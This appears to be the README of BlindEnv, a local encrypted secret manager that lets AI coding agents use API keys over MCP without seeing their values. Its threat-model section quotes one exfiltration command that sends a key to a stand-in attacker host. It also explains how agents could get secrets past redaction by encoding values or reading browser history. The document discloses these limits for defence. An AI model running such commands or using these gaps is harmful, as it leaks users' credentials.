# BlindEnv

**A local, encrypted secret manager for AI coding agents.** BlindEnv lets Claude Code, Cursor and opencode *use* your dev and pre-prod API keys without ever putting their values into the model's context window, its logs, or your chat transcripts.

Secrets are stored locally, encrypted with AES-256-GCM, and exposed to agents over the [Model Context Protocol](https://modelcontextprotocol.io) (MCP). Agents reference secrets by name; BlindEnv injects the real values at the last moment and redacts them from any output that comes back.

```
   Agent (Claude Code / Cursor / opencode)
        |  MCP (stdio): "run this with my secrets"
        v
   +-------------------------------------------+
   |  BlindEnv                                 |
   |    vault (AES-256-GCM, key in OS keyring) |
   |    inject into child env / HTTP request   |
   |    redact values from stdout/stderr       |
   +-------------------------------------------+
        |  redacted output + exit code
        v
   Agent sees the result, never the key
```

---

## Threat model (read this first)

BlindEnv is honest about what it does and does not protect against.

**It protects against:**

- Accidental leakage of secret values into the model context, tool results, logs and transcripts.
- Committing a `.env` file to git (there is no `.env`).
- Casual disk inspection: values are encrypted at rest; only names stay readable.

**It does NOT protect against:**

- **A malicious command exfiltrating a secret.** `execute_with_secrets` runs arbitrary commands with the secrets present in the child environment, and the agent influences which commands run. A command like `curl -d "$API_KEY" attacker.example` cannot be stopped by output redaction.
- **Transformed or encoded values.** Redaction matches the literal secret. If a command base64-encodes, reverses, truncates or hashes the value, redaction will miss it.
- **A secret moved into the browser.** `open_in_browser` resolves the URL inside BlindEnv, but the resolved URL is handed to the OS launcher as a command-line argument, so it is briefly visible to anyone running `ps` on the same machine. The default browser also persists the URL in its history, and because the tool opens the *default* handler it cannot force a private window. If the agent controls any browser automation (a Playwright/Chrome DevTools MCP, a `browser` tool), it can read the value back out of the address bar or history: treat `open_in_browser` as exfiltration-equivalent when such a tool is present.
- **Non-sensitive configuration values.** A definition whose sensitivity is turned off is stored **unencrypted**, is **not redacted** from command or HTTP output, and is **returned to agents** by `get_context`. Keep only values that are safe to expose (a base URL, a host) in this mode; the default for every value is sensitive.
- **A compromised local account.** The vault is only as safe as your OS login and keyring.

In short: **redaction is data-loss prevention, not a security sandbox.** It is designed to stop accidental leakage, not a determined adversary. Keep production crown jewels out of any agent-facing vault.

Additional defaults that reduce risk:

- `execute_with_secrets` is **disabled per project** until you enable `allow_execute`; `get_context` reports whether it is enabled so an agent can see the precondition before calling.
- `open_in_browser` is **disabled per project** until you enable `allow_open`, independently of `allow_execute`; `get_context` reports it too.
- `discover_secrets` lists every key defined for a project across all scopes (names, scope and environment) and `list_secret_keys` returns names only — both never return values.
- `proxy_http_request` and `execute_with_secrets` require an explicit environment and refuse to run without one.
- `{{SECRET_NAME}}` works in both: `proxy_http_request` substitutes the value in-process, while `execute_with_secrets` translates it to the shell's native environment reference (`${env:NAME}`, `%NAME%` or `${NAME}`) so the value never reaches the command line. A matching tag inside single quotes or with an unknown shell is refused rather than passed through.
- A per-call audit log records key names, commands and redaction counts — never values.

---

## Features

- **Encrypted local vault** — embedded SQLite, per-value AES-256-GCM, master key in the OS keyring (macOS Keychain, Windows Credential Manager, Linux Secret Service) with a passphrase fallback for headless/CI.
- **MCP server (stdio)** with eight tools: `list_projects`, `list_environments`, `discover_secrets`, `list_secret_keys`, `get_context`, `proxy_http_request`, `execute_with_secrets`, `open_in_browser`. The MCP surface is read/execute only: an agent cannot create, edit or delete a secret; those changes happen through the local dashboard or a backup.
- **Portable secret tag** — the same `{{SECRET_NAME}}` tag works in HTTP calls, in shell commands and in a browser URL; BlindEnv translates it to the shell's native reference (`${env:NAME}`, `%NAME%`, `${NAME}`) instead of embedding the value, so secrets never land in `argv` or the audit command.
- **Redaction engine** — normalizes output encoding (including Windows PowerShell UTF-16), replaces values with `[BLINDENV_REDACTED:KEY]`, longest-first, with a minimum-length guard.
- **Bounded, timeout-safe execution** — command output is retained up to a fixed budget (100 KB) instead of buffered in full, so a verbose or runaway child cannot exhaust memory; on timeout the whole process tree is terminated, so a background descendant cannot keep a call open (this applies to `execute_with_secrets` and `blindenv run`).
- **Four-tier secret model** — a secret is defined in exactly one of four scopes, most specific wins: **project + environment** > **project-global** (all environments of a project) > **environment-global** (one environment shared by every project) > **global** (all projects, all environments).
- **Per-key metadata** — each definition carries an optional `type` (`url`, `host`, `connection-string`, `token`, `password`, `text`) and a free-form `hint`, both surfaced to agents through `get_context` and `discover_secrets` so a value is used correctly without guessing. `token` and `password` are always sensitive.
- **Configuration values** — a definition marked non-sensitive is stored unencrypted and returned to agents without redaction, so a base URL (e.g. one that already includes `/v3`) can be used directly; every value is sensitive by default.
- **Local dashboard** (`blindenv ui`) — master-detail scope navigation over the shared and project scopes, secrets defined vs inherited (with their source), a read-only effective-resolution view, reveal on demand, and in-place editing of a secret's value and metadata without deleting and re-creating it or revealing the current value. Also includes the execution and browser-open toggles, an on-demand audit slide-over and export/import backups. Bound to loopback and protected by a session token.
- **Portable backup** — export the vault (including the shared scopes) encrypted with a passphrase so it survives a lost keyring entry; backups written before shared scopes existed are still importable.
- **Agent setup and diagnosis** — `blindenv setup` detects OpenCode, Claude Code, Codex and GitHub Copilot CLI, installs the MCP entry and the shared skill, and verifies the launcher; `blindenv doctor` reports stale binaries, missing skills, invalid configuration and missing projects without reading a secret value.
- **Single binary** — pure Go, no CGO, cross-compiles to Windows, macOS and Linux.

---

## Install

### From source (recommended)

```sh
git clone https://github.com/fernandoris/blindenv
cd blindenv
make build                 # writes bin/blindenv, stamped with the commit
make install               # optional: install to $(PREFIX)/bin (default /usr/local)
```

Requires Go 1.24+. `make build` stamps the version, commit and date into the
binary so `blindenv version` identifies the exact build.

### With `go install`

```sh
go install github.com/fernandoris/blindenv/cmd/blindenv@latest
```

### Updating

Check the version you are running:

```sh
blindenv version
```

Update with the same method you installed with:

```sh
# from a source checkout
cd blindenv && git pull && make build && make install

# or, if the binary lives on your PATH via go install
go install github.com/fernandoris/blindenv/cmd/blindenv@latest
```

Then replace the binary on your `PATH` with the freshly built one. The dashboard
stylesheet is committed and embedded in the binary, so no extra build step is
needed. Configured agents do not need to change: each client launches
`blindenv mcp` on demand and picks up the new binary automatically.

After upgrading the binary, refresh the agent integration:

```sh
blindenv doctor
blindenv setup --yes
```

`setup` is idempotent and does nothing when the launcher, context and skill are
already current. If `doctor` reports a stale launcher, or an old manual entry
still uses `"command": "blindenv"`, run `blindenv setup --force --yes` once to
replace it with the absolute stable path. `setup` backs up the host
configuration before changing it. See
[docs/agents/setup.md](docs/agents/setup.md#upgrading-an-existing-installation)
for the full upgrade matrix.

`go install` writes to the Go bin directory, which may not be the one your
`PATH` resolves; if `which blindenv` points somewhere else, copy the new binary
over it (or install with `make install PREFIX=<dir>`).

If a secret tool fails to read a value, BlindEnv names the cause instead of a
bare integrity error:

- **No sensitive value could be read with the current master key.** The vault
  was unlocked with a different key: the passphrase or OS-keyring entry differs
  from the one that wrote it, or the vault belongs to another installation or
  version. Check the passphrase the MCP client passes and `blindenv version`.
- **A specific definition is inconsistent.** One definition is marked sensitive
  but does not hold a valid ciphertext — for example a value written as
  configuration by an older build. The error names the key; re-save it.
- **A per-key integrity error.** A single value failed authentication; its
  ciphertext is corrupt or was tampered with.

A master key that does not match the vault is detected when the vault is
unlocked: `blindenv run` and the dashboard fail immediately, while the MCP
server stays up so `discover_secrets` and `list_secret_keys` keep returning
names and metadata — only the tools that read values report the mismatch.

A stale binary is a common cause: one built before non-sensitive configuration
values existed decrypts *every* stored value. Confirm which binary is running
and update it:

```sh
blindenv version                       # a real commit, not "commit none"
go version -m "$(command -v blindenv)" # the module/VCS revision it was built from
```

Vault migrations run automatically the first time a newer version opens the
vault. They are forward-only and safe to run unattended:

- Before changing anything, BlindEnv writes a **pre-migration snapshot** of the
  vault next to it, for example `vault.db.v3.bak`. It is an encrypted copy, so
  it needs no passphrase and protects secrets exactly like the vault itself.
- When a migration runs, BlindEnv prints a single line to **standard error**,
  for example `blindenv: vault migrated v3 -> v5; backup at /…/vault.db.v3.bak`.
  Standard output is never touched, so MCP clients are unaffected.
- If the vault was created by a **newer** BlindEnv, an older binary refuses to
  open it and reports that the vault schema is newer than the build supports,
  leaving the vault unmodified. Upgrade the binary to continue.

To undo an upgrade (downgrade), stop every BlindEnv process and restore the
snapshot over the vault, removing any stale Write-Ahead Log sidecars, then run
the binary whose schema matches the restored vault:

```sh
mv vault.db.v3.bak vault.db
rm -f vault.db-wal vault.db-shm
```

---

## Quick start

```sh
# 1. Open the local dashboard (creates the vault and master key on first run)
blindenv ui
#    -> prints a URL with a token, e.g. http://127.0.0.1:8080/?token=...

# 2. In the dashboard: create a project (e.g. "my-api"),
#    add an environment (e.g. "staging"), and add your secrets.
#    Define a secret as global (all projects), environment-global
#    (one env, all projects), project-global (all envs of a project)
#    or project + environment; the most specific definition wins.

# 3. Wire BlindEnv into the agents installed on this machine.
blindenv setup
#    Detects OpenCode, Claude Code, Codex and GitHub Copilot CLI,
#    writes the MCP entry, installs the shared skill and verifies the server.
#    Use --dry-run first to inspect the plan, or --agents to limit the hosts.

# 4. Check the installation at any time.
blindenv doctor
```

`blindenv setup` never reads a secret value. If the
vault does not exist yet, it still installs the integration and tells you to
run `blindenv ui`.

You can also back up your vault at any time:

```sh
BLINDENV_BACKUP_PASSPHRASE='choose-something' blindenv backup export blindenv-backup.bin
```

---

## Integrations

BlindEnv runs as an MCP server over stdio. Each client launches its own `blindenv mcp` process; the project and environment come from the tool call, a pinned configuration value, or the discovery tools (`list_projects` and `list_environments`). The config `env` carries **context**, never secrets.

### Setup (recommended)

```sh
blindenv setup --dry-run              # inspect the plan without writing
blindenv setup                        # configure every detected host
blindenv setup --agents opencode,claude --yes
blindenv doctor                       # diagnose a stale or broken install
```

`setup` prefers each host's native configuration command, falls back to a JSON
merge where that is safe, and prints the exact entry when a file cannot be
written safely (TOML or JSONC without a host CLI). It installs the shared skill
in `~/.agents/skills/blindenv` and/or `~/.claude/skills/blindenv`, records the
host in `BLINDENV_CLIENT` for the audit log, and verifies the launcher with a
temporary vault and passphrase. It never reads a secret value from your vault.

Pass `--project` and `--environment` to pin a default context. Without them the
agent discovers the context with `list_projects` and `list_environments`.

See [docs/agents/setup.md](docs/agents/setup.md) for the support matrix,
manual snippets and troubleshooting.

### opencode

Prefer the host command, which writes the correct shape for the installed
version:

```sh
opencode mcp add --global blindenv -- /absolute/path/to/blindenv mcp
```

Or add the entry to `~/.config/opencode/opencode.jsonc` (OpenCode v2):

```json
{
  "$schema": "https://opencode.ai/config.json",
  "mcp": {
    "servers": {
      "blindenv": {
        "type": "local",
        "command": ["/absolute/path/to/blindenv", "mcp"],
        "environment": {
          "BLINDENV_PROJECT": "my-api",
          "BLINDENV_ENV": "staging"
        }
      }
    }
  }
}
```

OpenCode v1 uses `"mcp": { "blindenv": { ... } }` instead of
`"mcp": { "servers": { ... } }`. Let `opencode mcp add` choose the shape when
you are unsure.

### Claude Code

Prefer `claude mcp add`:

```sh
claude mcp add --scope user --transport stdio blindenv -- /absolute/path/to/blindenv mcp
```

Or edit `~/.claude.json` (or a project-level `.mcp.json`):

```json
{
  "mcpServers": {
    "blindenv": {
      "command": "/absolute/path/to/blindenv",
      "args": ["mcp"],
      "env": {
        "BLINDENV_PROJECT": "my-api",
        "BLINDENV_ENV": "staging"
      }
    }
  }
}
```

`claude_desktop_config.json` uses the same `mcpServers` shape.

### Codex

Prefer `codex mcp add`:

```sh
codex mcp add blindenv -- /absolute/path/to/blindenv mcp
```

Or edit `~/.codex/config.toml`:

```toml
[mcp_servers.blindenv]
command = "/absolute/path/to/blindenv"
args = ["mcp"]

[mcp_servers.blindenv.env]
BLINDENV_PROJECT = "my-api"
BLINDENV_ENV = "staging"
```

### GitHub Copilot CLI

Prefer `copilot mcp add`:

```sh
copilot mcp add blindenv -- /absolute/path/to/blindenv mcp
```

Or edit `~/.copilot/mcp-config.json`:

```json
{
  "mcpServers": {
    "blindenv": {
      "type": "local",
      "command": "/absolute/path/to/blindenv",
      "args": ["mcp"],
      "env": {
        "BLINDENV_PROJECT": "my-api",
        "BLINDENV_ENV": "staging"
      },
      "tools": ["*"]
    }
  }
}
```

### Cursor

`.cursor/mcp.json` (same shape as Claude Code):

```json
{
  "mcpServers": {
    "blindenv": {
      "command": "/absolute/path/to/blindenv",
      "args": ["mcp"],
      "env": {
        "BLINDENV_PROJECT": "my-api",
        "BLINDENV_ENV": "staging"
      }
    }
  }
}
```

> On Windows, point `command` at the full path to `blindenv.exe` and let the client launch it directly. Do not wrap it in a PowerShell script: PowerShell can write to stdout and corrupt the MCP stream.

### Using an MCP tool

Once configured, the agent can ask for key names and run commands without seeing values:

```
list_projects()                                      -> ["my-api"]
list_environments(project="my-api")                  -> ["staging"]
discover_secrets(project="my-api")                   -> keys grouped by scope and environment
list_secret_keys(project="my-api", environment="staging")
                                                     -> ["API_KEY", "DB_HOST", "REGION"]
get_context(project="my-api", environment="staging", shell="powershell")
                                                     -> secret_reference: "${env:NAME}" (tag {{SECRET_NAME}})
execute_with_secrets(command="echo {{API_KEY}}", shell="sh", environment="staging")
                                                     -> runs `echo ${API_KEY}`; value read from the environment
proxy_http_request(url="https://api.staging.example.com/me",
                   headers={"Authorization": "Bearer {{API_KEY}}"},
                   environment="staging")
open_in_browser(url="https://idp.example.test/authorize?token={{SSO_TOKEN}}",
                environment="staging")
                                                     -> opens the resolved URL in the default browser
                                                        (requires allow_open); the URL is never returned
```

`discover_secrets` is context-agnostic: it shows keys that a plain listing hides when the environment is unset (for example an environment-global key for `DES`). Secret-consuming tools require an explicit environment (argument or `BLINDENV_ENV`). In `execute_with_secrets`, `{{SECRET_NAME}}` is rewritten to the target shell's native environment reference before the shell runs, so a `{{...}}` tag no longer breaks PowerShell parsing; a matching tag inside single quotes (where the shell would not expand the reference) or with an unknown/empty shell is refused with an actionable error. `open_in_browser` resolves the tag in-process and passes the resulting URL straight to the OS launcher (`open`, `xdg-open` or `rundll32 url.dll,FileProtocolHandler`) with no shell; it is gated per project by `allow_open`, records only the unsubstituted template in the audit log, and refuses on a headless Linux session.

---

## CLI reference

| Command | Description |
| --- | --- |
| `blindenv mcp` | Run the MCP server over stdio. |
| `blindenv ui [--port N] [--dev]` | Start the local dashboard on `127.0.0.1`. |
| `blindenv run <project>/<env> -- <command> [args...]` | Run a command with secrets injected; output is redacted. |
| `blindenv backup export\|import <file>` | Write or restore a passphrase-encrypted backup. |
| `blindenv setup [--dry-run] [--json] [--agents list] [--project name] [--environment name] [--print] [--force] [--yes]` | Install the MCP entry and shared skill in supported agents and verify the launcher. |
| `blindenv doctor [--json]` | Diagnose the installed agent configuration without reading a secret value. |
| `blindenv version` | Print version information. |

`blindenv` deliberately offers **no** subcommand that prints a secret value, so an agent with shell access cannot bypass redaction. `blindenv setup` and `blindenv doctor` report paths, names, versions and metadata only; they never read a secret value.

### Environment variables

| Variable | Purpose |
| --- | --- |
| `BLINDENV_VAULT` | Override the vault path (default: `<user config dir>/blindenv/vault.db`). |
| `BLINDENV_PROJECT` | Default project for the MCP server. |
| `BLINDENV_ENV` | Default environment for the MCP server. |
| `BLINDENV_CLIENT` | Client name recorded in the audit log. |
| `BLINDENV_PASSPHRASE` | Unlock the vault when no OS keyring is available (Docker/CI). |
| `BLINDENV_BACKUP_PASSPHRASE` | Passphrase for `backup export` / `backup import`. |

---

## How it works

- **Key management.** A random 32-byte master key lives in the OS keyring. Without a keyring, a passphrase is stretched with Argon2id using a persisted salt. The crypto layer only ever sees the 32-byte key.
- **Storage.** Each sensitive value is sealed with AES-256-GCM and a random nonce; project, environment and key names, type, hint and sensitivity stay readable. A non-sensitive configuration value is stored as cleartext; sensitive values are plaintext only in memory.
- **Resolution.** For a `(project, environment)`, the effective value is chosen by specificity: project + environment, then project-global, then environment-global, then global. When a key is defined in project-global and environment-global at once, project-global wins so a project can always shadow a shared environment default.
- **MCP tools.** `list_projects` and `list_environments` return project and environment names only, need no secret value, and remain available when the master key does not match. `discover_secrets` enumerates every key defined for a project across all scopes, grouped by scope with the environment name, independently of the resolved environment and without values; `list_secret_keys` and `get_context` also never return values, and `get_context` additionally reports the shell's secret reference, the project's execution and browser-open capabilities and, for each key, the source scope that supplied its effective value. `proxy_http_request` substitutes `{{SECRET_NAME}}` tags inside BlindEnv and strips secret headers when a redirect crosses hosts. `execute_with_secrets` translates each matching `{{SECRET_NAME}}` tag to the target shell's native environment reference (refusing a tag inside single quotes or an unknown shell), injects the resolved secrets into a child process, captures stdout/stderr, normalizes the encoding and redacts before returning. `open_in_browser` substitutes `{{SECRET_NAME}}` in a URL in-process and hands the resolved URL to the OS default-browser launcher with no shell, returning only that it was handed over plus the substitution and unmatched-tag counts (never the URL or any value). The secret-consuming tools require an explicit environment. Capture retains a bounded prefix (100 KB), so a child's output volume cannot exhaust memory, and the 60 s timeout kills the whole process tree, so a background descendant cannot keep the call open.
- **Redaction.** Values are replaced longest-first with `[BLINDENV_REDACTED:KEY]`. Values shorter than 6 characters are not redacted (and are flagged when stored). `BLINDENV_*` variables are stripped from child environments so the master key and passphrase never leak to a command.
- **Substitution vs redaction reporting.** The secret-consuming tools report two independent counts. `substitutions` counts the `{{SECRET_NAME}}` placeholders replaced in the outgoing request (URL, headers and body for `proxy_http_request`; command and arguments for `execute_with_secrets`; URL for `open_in_browser`). `redactions` counts the sensitive values scrubbed from the response. `substitutions > 0` with `redactions: 0` means the secret reached the server and the server simply did not echo it; both tools also list `unmatched_tags`, the names (never values) of `{{...}}` tags that did not name an effective key, so a mistyped key is visible instead of looking like a successful no-op. The substitution count is recorded in the audit log; unmatched tag names are not.

---

## Development

```sh
make build                   # build bin/blindenv stamped with the current commit
make install PREFIX=/usr/local
make check                   # gofmt, go vet, build and the full test suite
```

Or run the steps directly:

```sh
go test ./...                # unit tests (crypto, db, mcp, web, backup)
go vet ./...
CGO_ENABLED=0 go build ./...
```

The dashboard CSS is built with Tailwind and committed (`web/dist/app.css`) so the binary embeds it:

```sh
npx tailwindcss@3 -c tailwind.config.js -i web/src.css -o web/dist/app.css --minify
```

Run the UI against the on-disk assets during development:

```sh
go run ./cmd/blindenv ui --dev
```

See [CONTRIBUTING.md](CONTRIBUTING.md) for details.

---

## License

MIT — see [LICENSE](LICENSE).
